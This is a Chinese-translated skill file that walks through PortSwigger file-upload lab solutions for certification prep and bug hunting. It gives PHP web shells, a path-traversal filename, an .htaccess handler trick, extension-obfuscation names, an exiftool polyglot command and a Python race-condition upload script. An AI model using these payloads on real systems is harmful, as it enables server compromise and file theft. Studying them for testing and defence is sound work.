---
name: File Upload Vulnerabilities — Deep Dive
title: 文件上传漏洞 — 深度剖析
description: 完整的 PortSwigger 深度剖析，针对每一种实验变体给出精确的 Payload，并包含零日技术
platforms: [all]
severity_hint: 按实际影响评估（原难度：advanced）
tags: [portswigger, deep-dive, exploitation, zero-day, lab-solutions]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/file-upload/SKILL.md
license: Apache-2.0（仓库 LICENSE）
author: 未署名（上游仓库）
---

# 文件上传漏洞 — 深度剖析

> **深度剖析实验手册** — 涵盖每一种 PortSwigger 实验变体，附精确 Payload、
> 绕过技术以及零日扩展。🟢 学徒 🟡 从业者 🔴 专家

## 使用场景
- BSCP 认证备考
- 真实世界的漏洞赏金挖掘
- 构建漏洞利用链
- 理解绕过技术

## 前置条件
- Burp Suite Professional
- Burp Collaborator / interactsh
- 已配置代理的浏览器


## 工作流程
### 阶段 1：侦察
- 识别输入向量、参数与应用行为。
### 阶段 2：利用
- 应用标准的实验 Payload。
### 阶段 3：零日升级
- 对过滤器进行模糊测试、绕过 WAF，并与其他漏洞组合利用。

## 实验手册

### 实验 1：经由 Web Shell 的 RCE 🟢 学徒
```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```
以 `shell.php` 上传，通过 `/files/avatars/shell.php` 访问。
---

### 实验 2：Content-Type 绕过 🟢 学徒
在上传请求中将 `Content-Type: application/x-php` 改为 `Content-Type: image/jpeg`。
---

### 实验 3：路径穿越 🟡 从业者
```http
Content-Disposition: form-data; name="avatar"; filename="..%2fshell.php"
```
上传到启用了 PHP 执行的上级目录。
---

### 实验 4：扩展名黑名单绕过 🟡 从业者
尝试：`.php5`、`.shtml`、`.phtml`、`.phar`。或者先上传 `.htaccess`：
```
AddType application/x-httpd-php .l33t
```
然后上传 `shell.l33t`。
---

### 实验 5：扩展名混淆 🟡 从业者
`shell.php%00.jpg`（空字节）、`shell.php.`（结尾点号）、`shell.p." . "hp`（使校验器失效）。
---

### 实验 6：多语言 Web Shell（Polyglot） 🟡 从业者
```bash
exiftool -Comment="<?php echo 'START ' . file_get_contents('/home/carlos/secret') . ' END'; ?>" photo.jpg -o polyglot.php
```
有效的 JPEG + 可执行的 PHP。
---

### 实验 7：竞态条件上传 🔴 专家
上传 PHP 文件 → 服务器校验 → 若无效则删除。竞态：在删除之前访问文件：
```python
import threading, requests
def upload(): requests.post(URL, files={'avatar': ('shell.php', '<?php echo file_get_contents("/home/carlos/secret"); ?>')})
def read(): r = requests.get(FILE_URL); print(r.text)
for _ in range(100): threading.Thread(target=upload).start(); threading.Thread(target=read).start()
```
---


## 蓝队检测
- 监控访问日志中的异常 Payload。
- 在适用处实施严格的输入验证与参数化查询。
- 创建覆盖通用攻击模式的 WAF 规则。

## 零日研究
当标准技术失效时：
1. 识别过滤器/WAF
2. 使用 Burp Intruder 自定义字典进行模糊测试
3. 在 GitHub/Twitter 上搜索新的绕过方式
4. 与其他漏洞组合以提升影响
5. 尝试编码变体：URL、双重 URL、unicode、hex


## 关键概念
| 概念 | 描述 |
|---------|-------------|
| PortSwigger 向量 | 针对各类漏洞的标准化方法。 |
| Payload 编码 | 修改 Payload 以绕过基于简单字符串匹配的 WAF。 |


## 输出格式
```
漏洞深度剖析报告
==============================
目标向量：[端点]
绕过技术：[绕过方式说明]
使用的 Payload：[Payload]
影响说明：[影响]
```

## 🔵 蓝队
- 部署健壮的 WAF 规则以检测异常。
- 监控日志中的异常访问模式。

## 🛡️ 修复与缓解策略
- **输入验证：** 对所有输入进行净化处理与严格的类型检查。
- **最小权限：** 约束组件的执行边界。


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- [PortSwigger Labs](https://portswigger.net/web-security/all-labs)
- [PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings)
- [HackTricks](https://book.hacktricks.xyz/)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/bug-hunting/deep-dive-labs/file-upload/SKILL.md)
> 作者：未署名（上游仓库）；许可证：Apache-2.0（仓库 LICENSE）
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
